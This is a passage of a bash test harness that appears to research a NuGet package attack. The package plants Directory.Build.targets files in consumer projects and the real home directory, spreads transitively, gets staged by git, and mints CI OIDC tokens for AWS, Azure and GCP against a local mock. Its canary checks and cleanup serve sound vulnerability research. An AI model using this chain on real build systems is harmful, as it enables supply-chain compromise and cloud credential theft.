  if [ -f "$fix/repo/src/B/obj/B.csproj.nuget.g.props" ]; then
    grep -q "contentFiles/any/any" "$fix/repo/src/B/obj/B.csproj.nuget.g.props" && btrav=yes
  fi
  echo "RESULT arm=PROJREF sdk=$sdk rc1=$rc1 pkg_project=A observer=B observer_has_package_ref=no observer_refs=A=yes observer_own_props_item=$btrav plant_project_dir_A=$p_a plant_project_dir_B=$p_b canary_after_build1=$([ "$c1" = none ] && echo no || echo yes) rc2=$rc2 canaries_after_build2=$c2"
  verdict PROJREF "plant_project_dir_B=yes,canary_after_build1=no" "plant_project_dir_B=$p_b,canary_after_build1=$([ "$c1" = none ] && echo no || echo yes)"
}

arm_TRANS_DEF() { # victim -> intermediate -> attacker package, DEFAULT dependency entry
  local fix sdk tfm rc1 rc2 items pm planted c2 assets cf
  fix="$(new_fixture TRANS-DEF)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "TRANS-DEF"; write_mkpkg "$fix/mkpkg.py"
  write_mkpkg_intermediate "$fix/mkpkg_int.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR TRANS-DEF mkpkg"; return; }
  python3 -I "$fix/mkpkg_int.py" "$fix/feed/Lab.Intermediate.1.0.0.nupkg" Lab.Intermediate 1.0.0 Lab.DataOnly 1.0.0 "" \
    >/dev/null || { echo "HARNESS-ERROR TRANS-DEF carrier"; return; }
  project "$fix/repo/src/Victim" "$tfm" "pkg:Lab.Intermediate"
  rc1="$(bld "$fix" "$fix/repo/src/Victim")"
  items="$(root_props_items "$fix/repo/src/Victim" Victim)"
  pm="$(props_mentions "$fix/repo/src/Victim" Victim "lab.dataonly")"
  assets=no; cf=no
  [ -f "$fix/repo/src/Victim/obj/project.assets.json" ] && assets=yes
  if [ "$assets" = yes ]; then
    if grep -qi '"Lab.DataOnly"' "$fix/repo/src/Victim/obj/project.assets.json" 2>/dev/null; then cf=yes; fi
  fi
  planted=no; [ -f "$fix/repo/src/Victim/Directory.Build.targets" ] && planted=yes
  rc2="$(bld "$fix" "$fix/repo/src/Victim")"
  c2="$(canaries "$fix")"
  echo "RESULT arm=TRANS-DEF sdk=$sdk rc1=$rc1 direct_ref=intermediate_only dep_entry=default(uintouched) in_graph_labdataonly=$cf props_items=$items props_mentions_labdataonly=$pm planted=$planted rc2=$rc2 canaries=$c2"
  verdict TRANS-DEF "canaries=none" "canaries=$c2"
}

arm_TRANS_CF() { # same, but the intermediate opts contentFiles in explicitly (NOT include="All")
  local fix sdk tfm rc1 rc2 items pm planted c2 assets cf
  fix="$(new_fixture TRANS-CF)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "TRANS-CF"; write_mkpkg "$fix/mkpkg.py"
  write_mkpkg_intermediate "$fix/mkpkg_int.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR TRANS-CF mkpkg"; return; }
  python3 -I "$fix/mkpkg_int.py" "$fix/feed/Lab.Intermediate.1.0.0.nupkg" Lab.Intermediate 1.0.0 Lab.DataOnly 1.0.0 "contentFiles" \
    >/dev/null || { echo "HARNESS-ERROR TRANS-CF carrier"; return; }
  project "$fix/repo/src/Victim" "$tfm" "pkg:Lab.Intermediate"
  rc1="$(bld "$fix" "$fix/repo/src/Victim")"
  items="$(root_props_items "$fix/repo/src/Victim" Victim)"
  pm="$(props_mentions "$fix/repo/src/Victim" Victim "lab.dataonly")"
  assets=no; cf=no
  [ -f "$fix/repo/src/Victim/obj/project.assets.json" ] && assets=yes
  if [ "$assets" = yes ]; then
    if grep -qi '"Lab.DataOnly"' "$fix/repo/src/Victim/obj/project.assets.json" 2>/dev/null; then cf=yes; fi
  fi
  planted=no; [ -f "$fix/repo/src/Victim/Directory.Build.targets" ] && planted=yes
  rc2="$(bld "$fix" "$fix/repo/src/Victim")"
  c2="$(canaries "$fix")"
  echo "RESULT arm=TRANS-CF sdk=$sdk rc1=$rc1 direct_ref=intermediate_only dep_entry=include=contentFiles in_graph_labdataonly=$cf props_items=$items props_mentions_labdataonly=$pm planted=$planted rc2=$rc2 canaries=$c2"
  cfp=no; [ "$items" != "0" ] && cfp=yes
  verdict TRANS-CF "props_items=1,planted=yes" "props_items=$items,planted=$planted"
}

# ---------------------------------------------------------------- downstream
arm_OIDCMINT() { # the planted target MINTS the OIDC token; claims only, token never written
  local fix sdk tfm rc1 rc2 planted c2 mint aud sub iss ref_ jobwf repo
  fix="$(new_fixture OIDCMINT)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; set_env "$fix"
  export DH12_MINT_SCRIPT="$fix/mint.py"
  export DH12_AUDIENCE="sts.amazonaws.com"
  write_payload_oidc "$fix/payload.targets"; write_mint_helper "$fix/mint.py"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR OIDCMINT mkpkg"; return; }
  project "$fix/repo/src/Victim" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  rc1="$(bld "$fix" "$fix/repo/src/Victim")"
  planted=no; [ -f "$fix/repo/src/Victim/Directory.Build.targets" ] && planted=yes
  rc2="$(bld "$fix" "$fix/repo/src/Victim")"
  c2="$(canaries "$fix")"
  local probe="$fix/canary/oidc-mint-Victim.txt"
  mint="$(line_field "$probe" minted)"; aud="$(line_field "$probe" aud)"
  sub="$(line_field "$probe" sub)"; iss="$(line_field "$probe" iss)"
  ref_="$(line_field "$probe" ref)"; jobwf="$(line_field "$probe" job_workflow_ref)"
  repo="$(line_field "$probe" repository)"
  echo "RESULT arm=OIDCMINT sdk=$sdk rc1=$rc1 planted=$planted rc2=$rc2 canaries=$c2 minted=$mint audience_requested=sts.amazonaws.com aud=$aud iss=$iss sub=$sub repository=$repo ref=$ref_ job_workflow_ref=$jobwf token_written=no"
  [ -f "$probe" ] && echo "PROBE arm=OIDCMINT $(tr '\n' '|' < "$probe")"
  verdict OIDCMINT "minted=yes" "minted=$mint"
}

arm_COMMIT() { # the implant is visible to git and would be carried by `git add -A`
  local fix sdk tfm rc1 untracked staged c2
  fix="$(new_fixture COMMIT)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "COMMIT"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR COMMIT mkpkg"; return; }
  project "$fix/repo/src/Victim" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  ( cd "$fix/repo" && git init -q . && git config user.email replay@example.invalid && git config user.name replay \
      && printf 'bin/\nobj/\n' > .gitignore && git add .gitignore src && git commit -qm fixture ) >/dev/null 2>&1
  rc1="$(bld "$fix" "$fix/repo/src/Victim")"
  untracked=no; staged=no
  ( cd "$fix/repo" && git status --porcelain | grep -q 'Directory.Build.targets' ) && untracked=yes
  ( cd "$fix/repo" && git add -A >/dev/null 2>&1 && git diff --cached --name-only | grep -q 'Directory.Build.targets' ) && staged=yes
  c2="$(canaries "$fix")"
  echo "RESULT arm=COMMIT sdk=$sdk rc1=$rc1 git_index_sees_implant=$untracked git_add_all_stages_it=$staged commits_made=0 push=no canaries=$c2"
  verdict COMMIT "git_index_sees_implant=yes,git_add_all_stages_it=yes" "git_index_sees_implant=$untracked,git_add_all_stages_it=$staged"
}


arm_PUBLISH_REAL() { # real runner paths: publish to $HOME/work/<sandbox>/publish -> 3 up = $HOME
  local fix sdk tfm pub probe sandbox home rc_pub rc2 c2 p_home clean
  fix="$(new_fixture PUBLISH-REAL)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  home="${HOME:-/root}"
  if [ ! -d "$home/work" ]; then
    echo "RESULT arm=PUBLISH-REAL sdk=$sdk skipped=no-home-work-dir home=$home"
    return
  fi
  sandbox="$home/work/dh12-r2-publish"
  pub="$sandbox/publish"
  probe="$sandbox/probe/App"
  rm -rf "$sandbox"
  global_json "$fix" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "PUBLISHREAL"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR PUBLISH-REAL mkpkg"; return; }
  project "$fix/repo" "$tfm" "pkg:Lab.DataOnly:build;buildTransitive;analyzers"
  feed_config "$fix/repo" "$fix/feed"
  rc_pub=0
  ( cd "$fix/repo" && dotnet publish "$fix/repo/repo.csproj" -nodeReuse:false -v:m --nologo -o "$pub" ) > "$fix/last-publish.log" 2>&1
  rc_pub=$?
  p_home=no; [ -f "$home/Directory.Build.targets" ] && p_home=yes
  # probe project BELOW the real home: its ancestor search reaches $HOME and imports the plant
  mkdir -p "$probe"; global_json "$probe" "$sdk"; feed_config "$probe" "$fix/feed"
  project "$probe" "$tfm" ""
  rc2="$(bld "$probe" "$probe/App.csproj")"
  c2="$(canaries "$fix")"
  echo "RESULT arm=PUBLISH-REAL sdk=$sdk rc_publish=$rc_pub home=$home publish_dir=$pub publish_outside_checkout=yes plant_real_home=$p_home probe_build_rc=$rc2 canaries=$c2"
  rm -f "$home/Directory.Build.targets"
  rm -rf "$sandbox"
  clean=no
  [ ! -e "$home/Directory.Build.targets" ] && [ ! -e "$sandbox" ] && clean=yes
  echo "RESULT arm=PUBLISH-REAL-CLEANUP home_plant_removed=$clean sandbox_removed=$([ ! -e "$sandbox" ] && echo yes || echo no)"
  if [ "$clean" = yes ] && [ "$p_home" = yes ] && [ "$c2" != none ]; then
    verdict PUBLISH-REAL "plant_real_home=yes,canary=yes,cleanup=yes" "plant_real_home=$p_home,canary=yes,cleanup=$clean"
  else
    verdict PUBLISH-REAL "plant_real_home=yes,canary=yes,cleanup=yes" "plant_real_home=$p_home,canary=$([ "$c2" = none ] && echo no || echo yes),cleanup=$clean"
  fi
}

# ---------------------------------------------------------------- R3: strictly edge-free same invocation
arm_EF() { # .sln order A->B, NO dependency of any kind, one node: observer must evaluate late
  local fix sdk tfm rc c p_root p_obs si
  fix="$(new_fixture EF)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; global_json "$fix/repo" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "EF"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR EF mkpkg"; return; }
  mkdir -p "$fix/repo"
  root_project_with_pkg "$fix/repo/A.csproj" "$tfm"
  project "$fix/repo/src/B" "$tfm" ""
  sol_two_nodep "$fix/repo/sol.sln" "A.csproj" "src\\B\\B.csproj" \
    "33333333-3333-3333-3333-333333333333" "44444444-4444-4444-4444-444444444444"
  restore "$fix/repo" "$fix/repo/sol.sln" >/dev/null
  rc="$(bld "$fix/repo" "$fix/repo/sol.sln" "--no-restore -m:1 -p:BuildInParallel=false")"
  c="$(canaries "$fix")"
  p_root=no; [ -f "$fix/repo/Directory.Build.targets" ] && p_root=yes
  p_obs=no; [ -f "$fix/repo/src/B/Directory.Build.targets" ] && p_obs=yes
  si=no; [ "$c" != "none" ] && si=yes
  echo "RESULT arm=EF sdk=$sdk rc=$rc builds=1 sln_order=A,B edge=none pkg_project=A observer=B observer_refs_A=no plant_at_checkout_root=$p_root plant_observer_dir=$p_obs same_invocation=$si canaries=$c"
  [ -f "$fix/canary/canary-EF-B.txt" ] && echo "PROBE arm=EF canary=$(tr '\n' '|' < "$fix/canary/canary-EF-B.txt")"
  verdict EF "same_invocation=yes,plant_observer_dir=no" "same_invocation=$si,plant_observer_dir=$p_obs"
}

arm_EF_REV() { # control: identical solution, .sln lists the observer FIRST -> observer evaluated early
  local fix sdk tfm rc c p_root p_obs si
  fix="$(new_fixture EF-REV)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; global_json "$fix/repo" "$sdk"; set_env "$fix"
  write_payload "$fix/payload.targets" "EFREV"; write_mkpkg "$fix/mkpkg.py"
  mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion \
    || { echo "HARNESS-ERROR EF-REV mkpkg"; return; }
  mkdir -p "$fix/repo"
  root_project_with_pkg "$fix/repo/A.csproj" "$tfm"
  project "$fix/repo/src/B" "$tfm" ""
  sol_two_nodep_rev "$fix/repo/sol.sln" "A.csproj" "src\\B\\B.csproj" \
    "33333333-3333-3333-3333-333333333333" "44444444-4444-4444-4444-444444444444"
  restore "$fix/repo" "$fix/repo/sol.sln" >/dev/null
  rc="$(bld "$fix/repo" "$fix/repo/sol.sln" "--no-restore -m:1 -p:BuildInParallel=false")"
  c="$(canaries "$fix")"
  p_root=no; [ -f "$fix/repo/Directory.Build.targets" ] && p_root=yes
  p_obs=no; [ -f "$fix/repo/src/B/Directory.Build.targets" ] && p_obs=yes
  si=no; [ "$c" != "none" ] && si=yes
  echo "RESULT arm=EF-REV sdk=$sdk rc=$rc builds=1 sln_order=B,A edge=none pkg_project=A observer=B observer_refs_A=no plant_at_checkout_root=$p_root plant_observer_dir=$p_obs same_invocation=$si canaries=$c"
  verdict EF-REV "same_invocation=no,plant_observer_dir=no" "same_invocation=$si,plant_observer_dir=$p_obs"
}

arm_EF_PAR() { # bound: same edge-free shape, DEFAULT parallelism, three fresh runs (a race is possible)
  local sdk r fix tfm rc c yes=0
  sdk="$1"
  for r in 1 2 3; do
    fix="$(new_fixture "EF-PAR-$r")"; tfm="$(tfm_for "$sdk")"
    feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; global_json "$fix/repo" "$sdk"; set_env "$fix"
    write_payload "$fix/payload.targets" "EFPAR$r"; write_mkpkg "$fix/mkpkg.py"
    mkpkg_n "$fix/feed/Lab.DataOnly.1.0.0.nupkg" "$fix/payload.targets" 3 companion >/dev/null 2>&1
    mkdir -p "$fix/repo"
    root_project_with_pkg "$fix/repo/A.csproj" "$tfm"
    project "$fix/repo/src/B" "$tfm" ""
    sol_two_nodep "$fix/repo/sol.sln" "A.csproj" "src\\B\\B.csproj" \
      "33333333-3333-3333-3333-333333333333" "44444444-4444-4444-4444-444444444444"
    restore "$fix/repo" "$fix/repo/sol.sln" >/dev/null
    rc="$(bld "$fix/repo" "$fix/repo/sol.sln" "--no-restore")"
    c="$(canaries "$fix")"
    [ "$c" != "none" ] && yes=$((yes + 1))
    echo "RESULT arm=EF-PAR run=$r sdk=$sdk rc=$rc builds=1 sln_order=A,B edge=none msbuild=default_parallel canaries=$c same_invocation=$([ "$c" = none ] && echo no || echo yes)"
  done
  echo "RESULT arm=EF-PAR sdk=$sdk runs=3 same_invocation_runs=$yes/3"
  echo "NOTE arm=EF-PAR is a bound, not a claim: with no ordering edge the same-invocation effect depends on the observer being evaluated after the consumer's copy; default parallelism may race."
}

# ---------------------------------------------------------------- R3: claims -> credential (LOCAL MOCK)
arm_mock() { # $1=sdk $2=arm $3=policy $4=audience $5=mode $6=clock_offset $7=expected(decision,cred)
  local fix sdk tfm rc p_root p_obs si label probe minted decision reason cred sub audv mport tport
  sdk="$1"; label="$2"; fix="$(new_fixture "$label")"; tfm="$(tfm_for "$sdk")"
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; global_json "$fix/repo" "$sdk"; set_env "$fix"
  write_payload_mock "$fix/payload.targets" "$label" "$3" "$4" "$5" "$6"
  python3 "$MOCK_DIR/mkpkg_mock.py" "$fix/feed/Lab.DataOnly.1.0.0.nupkg" \
    "$fix/payload.targets" "$MOCK_DIR/mintpost.py" >/dev/null \
    || { echo "HARNESS-ERROR $label mkpkg"; return; }
  mkdir -p "$fix/repo"
  root_project_with_pkg "$fix/repo/A.csproj" "$tfm"
  project "$fix/repo/src/B" "$tfm" ""
  sol_two_nodep "$fix/repo/sol.sln" "A.csproj" "src\\B\\B.csproj" \
    "33333333-3333-3333-3333-333333333333" "44444444-4444-4444-4444-444444444444"
  restore "$fix/repo" "$fix/repo/sol.sln" >/dev/null
  rc="$(bld "$fix/repo" "$fix/repo/sol.sln" "--no-restore -m:1 -p:BuildInParallel=false")"
  p_root=no; [ -f "$fix/repo/Directory.Build.targets" ] && p_root=yes
  p_obs=no; [ -f "$fix/repo/src/B/Directory.Build.targets" ] && p_obs=yes
  probe="$fix/repo/dh12-mintpost-$label-B.txt"
  minted=no; decision=-; reason=-; cred=-; sub=-; audv=-; tport=-
  if [ -f "$probe" ]; then
    minted="$(line_field "$probe" minted)"
    decision="$(line_field "$probe" mock_decision)"
    reason="$(line_field "$probe" mock_reason)"
    cred="$(line_field "$probe" mock_credential_issued)"
    sub="$(line_field "$probe" sub)"
    audv="$(line_field "$probe" aud)"
    tport="$(line_field "$probe" mock_port)"
  fi
  si=no; [ "$minted" = yes ] && si=yes
  echo "RESULT arm=$label sdk=$sdk rc=$rc shape=EF builds=1 sln_order=A,B edge=none plant_at_checkout_root=$p_root same_invocation=$si minted=$minted audience_requested=$4 aud=$audv sub=$sub mock_decision=$decision mock_reason=$reason credential_issued=$cred mock_port=$tport token_written=no"
  [ -f "$probe" ] && echo "PROBE arm=$label $(tr '\n' '|' < "$probe")"
  verdict "$label" "$7" "decision=$decision,credential=$cred"
}

# ---------------------------------------------------------------- R3: the band shape (one job, end to end)
arm_BAND_E2E() { # same invocation + publish outside checkout -> real $HOME plant + probe mints
  local fix sdk tfm home pub probe probe_root sandbox rc_si rc_pub rc2 si ph pe n mints allows clean preexisting
  fix="$(new_fixture BAND-E2E)"; sdk="$1"; tfm="$(tfm_for "$sdk")"
  home="${HOME:-/root}"; sandbox="$home/work/e160r3-publish"; pub="$sandbox/publish"
  probe_root="$home/work/e160r3-probe"; probe="$probe_root/App"
  rm -rf "$sandbox" "$probe_root"
  preexisting=no; [ -e "$home/Directory.Build.targets" ] && preexisting=yes
  if [ "$preexisting" = yes ]; then
    echo "RESULT arm=BAND-E2E sdk=$sdk skipped=preexisting-home-plant home=$home (refusing to overwrite or delete a file this harness did not create)"
    return
  fi
  feed_config "$fix" "$fix/feed"; global_json "$fix" "$sdk"; global_json "$fix/repo" "$sdk"; set_env "$fix"
  write_payload_mock "$fix/payload.targets" "BAND-E2E" "WILD" "sts.amazonaws.com" "normal" "0"
  python3 "$MOCK_DIR/mkpkg_mock.py" "$fix/feed/Lab.DataOnly.1.0.0.nupkg" \
    "$fix/payload.targets" "$MOCK_DIR/mintpost.py" >/dev/null \
    || { echo "HARNESS-ERROR BAND-E2E mkpkg"; return; }
  mkdir -p "$fix/repo"
  root_project_with_pkg "$fix/repo/A.csproj" "$tfm"
  project "$fix/repo/src/B" "$tfm" ""
  sol_two_nodep "$fix/repo/sol.sln" "A.csproj" "src\\B\\B.csproj" \
    "33333333-3333-3333-3333-333333333333" "44444444-4444-4444-4444-444444444444"
  restore "$fix/repo" "$fix/repo/sol.sln" >/dev/null
  # 1) SAME INVOCATION: one build; A copies the item to the checkout root, B is evaluated after
  rc_si="$(bld "$fix/repo" "$fix/repo/sol.sln" "--no-restore -m:1 -p:BuildInParallel=false")"
  si=no; [ -f "$fix/repo/dh12-mintpost-BAND-E2E-B.txt" ] && si=yes
  # 2) PUBLISH OUT OF THE CHECKOUT: publish base is 3 levels below the real $HOME
  ( cd "$fix/repo" && dotnet publish "$fix/repo/A.csproj" -nodeReuse:false -v:m --nologo -o "$pub" ) \
      > "$fix/last-publish.log" 2>&1
  rc_pub=$?
  ph=no; [ -f "$home/Directory.Build.targets" ] && ph=yes
  # 3) ABOVE THE WORKSPACE: a probe built below $HOME imports the $HOME plant and mints
  mkdir -p "$probe"; global_json "$probe" "$sdk"; feed_config "$probe" "$fix/feed"
  project "$probe" "$tfm" ""
  rc2="$(bld "$probe" "$probe/App.csproj")"
  pe=no; [ -f "$home/dh12-mintpost-BAND-E2E-App.txt" ] && pe=yes
  # 4) count mints and mock Allows across the three executions
  n=0; allows=0
  for f in "$fix/repo"/dh12-mintpost-BAND-E2E-*.txt "$home"/dh12-mintpost-BAND-E2E-*.txt; do
    [ -f "$f" ] || continue
    n=$((n + 1))
    grep -q '^mock_decision=Allow$' "$f" && allows=$((allows + 1))
  done
  echo "RESULT arm=BAND-E2E sdk=$sdk rc_same_invocation=$rc_si builds_same_invocation=1 sln_order=A,B edge=none same_invocation=$si plant_at_checkout_root=$([ -f "$fix/repo/Directory.Build.targets" ] && echo yes || echo no) publish_outside_checkout=yes rc_publish=$rc_pub publish_dir=$pub plant_real_home=$ph preexisting_home_plant=$preexisting rc_probe=$rc2 above_workspace_exec=$pe mints=$n mock_allows=$allows credential_issued=$([ "$allows" -gt 0 ] && echo yes || echo no) token_written=no"
  # 5) cleanup the REAL home and re-check
  rm -f "$home/Directory.Build.targets" "$home/dh12-mintpost.py"
  rm -f "$home"/dh12-mintpost-BAND-E2E-*.txt
  rm -rf "$sandbox" "$probe_root"
  clean=no
  if [ ! -e "$home/Directory.Build.targets" ] && [ ! -e "$home/dh12-mintpost.py" ] \
     && [ ! -e "$sandbox" ] && [ ! -e "$probe_root" ]; then clean=yes; fi
  echo "RESULT arm=BAND-E2E-CLEANUP home_plant_removed=$([ ! -e "$home/Directory.Build.targets" ] && echo yes || echo no) helper_removed=$([ ! -e "$home/dh12-mintpost.py" ] && echo yes || echo no) probe_removed=$([ ! -e "$probe_root" ] && echo yes || echo no) publish_sandbox_removed=$([ ! -e "$sandbox" ] && echo yes || echo no) clean=$clean"
  verdict BAND-E2E "same_invocation=yes,plant_real_home=yes,above_workspace_exec=yes,credential_issued=yes,cleanup=yes" \
    "same_invocation=$si,plant_real_home=$ph,above_workspace_exec=$pe,credential_issued=$([ "$allows" -gt 0 ] && echo yes || echo no),cleanup=$clean"
}

# ---------------------------------------------------------------- run
CHOSEN_SDKS=""
# The name-form wildcard control is expected to DENY when this repository mints the
# immutable subject format (owner/repo IDs in the sub) and to ALLOW when it mints the
# name form. Which one happened is recorded per arm as subject_format.
case "$SUB_FORMAT" in
  immutable) WILDNAME_EXP="decision=Deny,credential=no" ;;
  *)         WILDNAME_EXP="decision=Allow,credential=yes" ;;
esac
for band in $(echo "$BANDS" | tr ',' ' '); do
  SDK="$(pick_sdk "$band")"
  if [ -z "${SDK:-}" ]; then
    echo "SKIP band=$band reason=no-sdk-in-band-present"
    continue
  fi
  if [ "$band" = "10" ] && [ "$SDK" != "10.0.405" ]; then echo "WARN band=10 preferred=10.0.405 chose=$SDK"; fi
  if [ "$band" = "11" ] && [ "$SDK" != "11.0.101" ]; then echo "WARN band=11 preferred=11.0.101 chose=$SDK"; fi
  echo "SDK-CHOSEN band=$band version=$SDK"
  LAST_SDK="$SDK"
  CHOSEN_SDKS="$CHOSEN_SDKS $SDK"
  for arm in $(echo "$ARMS" | tr ',' ' '); do
    LAST_ARM="$arm"
    echo "--------------------------------------------------------------"
    echo "ARM $arm sdk=$SDK utc=$(date -u +%H:%M:%SZ)"
    case "$arm" in
      B)             arm_B "$SDK" ;;
      CTL)           arm_CTL "$SDK" ;;
      CAP4)          arm_CAP4 "$SDK" ;;
      SHALLOW)       arm_SHALLOW "$SDK" ;;
      CI)            arm_CI "$SDK" ;;
      SAMEBUILD)     arm_SAMEBUILD "$SDK" ;;
      SAMEBUILD-REV) arm_SAMEBUILD_REV "$SDK" ;;
      SAMEBUILD-PAR) arm_SAMEBUILD_PAR "$SDK" ;;
      OUT1)          arm_OUT1 "$SDK" ;;
      NOREPO)        arm_NOREPO "$SDK" ;;
      PUBLISH)       arm_PUBLISH "$SDK" ;;
      DEFREACH)      arm_DEFREACH "$SDK" ;;
      SHADOW)        arm_SHADOW "$SDK" ;;
      PROJREF)       arm_PROJREF "$SDK" ;;
      TRANS-DEF)     arm_TRANS_DEF "$SDK" ;;
      TRANS-CF)      arm_TRANS_CF "$SDK" ;;
      OIDCMINT)      arm_OIDCMINT "$SDK" ;;
      COMMIT)        arm_COMMIT "$SDK" ;;
      PUBLISH-REAL)  : ;;   # one-shot, after the last band (it plants in the real $HOME)
      EF)            arm_EF "$SDK" ;;
      EF-REV)        arm_EF_REV "$SDK" ;;
      EF-PAR)        arm_EF_PAR "$SDK" ;;
      MOCK-WILD)     arm_mock "$SDK" MOCK-WILD     WILD     sts.amazonaws.com    normal 0 "decision=Allow,credential=yes" ;;
      MOCK-WILD-NAME) arm_mock "$SDK" MOCK-WILD-NAME WILDNAME sts.amazonaws.com   normal 0 "$WILDNAME_EXP" ;;
      MOCK-MAIN)     arm_mock "$SDK" MOCK-MAIN     MAIN     sts.amazonaws.com    normal 0 "decision=Deny,credential=no" ;;
      MOCK-REFPIN)   arm_mock "$SDK" MOCK-REFPIN   REFPIN   sts.amazonaws.com    normal 0 "decision=Allow,credential=yes" ;;
      MOCK-AZURE)    arm_mock "$SDK" MOCK-AZURE    AZURE    api://AzureADTokenExchange normal 0 "decision=Allow,credential=yes" ;;
      MOCK-GCP)      arm_mock "$SDK" MOCK-GCP      GCP      "$GCP_AUD"            normal 0 "decision=Allow,credential=yes" ;;
      MOCK-NEG-OWNER)  arm_mock "$SDK" MOCK-NEG-OWNER  NEGOWNER sts.amazonaws.com  normal 0 "decision=Deny,credential=no" ;;
      MOCK-NEG-AUD)    arm_mock "$SDK" MOCK-NEG-AUD    WILD     api://AzureADTokenExchange normal 0 "decision=Deny,credential=no" ;;
      MOCK-NEG-TAMPER) arm_mock "$SDK" MOCK-NEG-TAMPER WILD     sts.amazonaws.com    tamper 0 "decision=Deny,credential=no" ;;
      MOCK-NEG-EXP)    arm_mock "$SDK" MOCK-NEG-EXP    WILD     sts.amazonaws.com    normal 400 "decision=Deny,credential=no" ;;
      BAND-E2E)      : ;;   # one-shot, after the last band (it plants in the real $HOME)
      *) echo "SKIP arm=$arm reason=unknown" ;;
    esac
  done
done

# BAND-E2E is deliberately ONE-SHOT and LAST: it plants a file in the real $HOME,
# which is an ancestor of $RUNNER_TEMP, so any later build in this job would import it.
# It is run once per served train, and it cleans up the real-home plant itself.
case ",$ARMS," in
  *,BAND-E2E,*)
    for _sdk in $CHOSEN_SDKS; do
      LAST_ARM="BAND-E2E"
      echo "--------------------------------------------------------------"
      echo "ARM BAND-E2E sdk=$_sdk utc=$(date -u +%H:%M:%SZ) (one-shot, last)"
      arm_BAND_E2E "$_sdk"
    done
    ;;
esac

echo "=============================================================="
echo "DONE utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
mock_stop

if [ "$KEEP" -eq 1 ]; then
  echo "TEARDOWN skipped (--keep) path=$OUT_BASE"
else
  rm -rf "$OUT_BASE"
  if [ -e "$OUT_BASE" ]; then echo "TEARDOWN FAILED path=$OUT_BASE still exists"; else echo "TEARDOWN ok path=$OUT_BASE removed"; fi
fi
# defensive real-home check: only files this harness writes, and the plant only if it is ours
_home="${HOME:-/root}"
if [ -e "$_home/Directory.Build.targets" ] && grep -q 'DH12 R3 payload' "$_home/Directory.Build.targets" 2>/dev/null; then
  rm -f "$_home/Directory.Build.targets"
fi
rm -f "$_home/dh12-mintpost.py" "$_home"/dh12-mintpost-BAND-E2E-*.txt
if [ -e "$_home/Directory.Build.targets" ]; then echo "TEARDOWN WARN home plant still present (not created by this harness)"; else echo "TEARDOWN home-clean no-plant-in-HOME"; fi
echo "NOTE: no branch, no workflow run and no secret is created by this script."
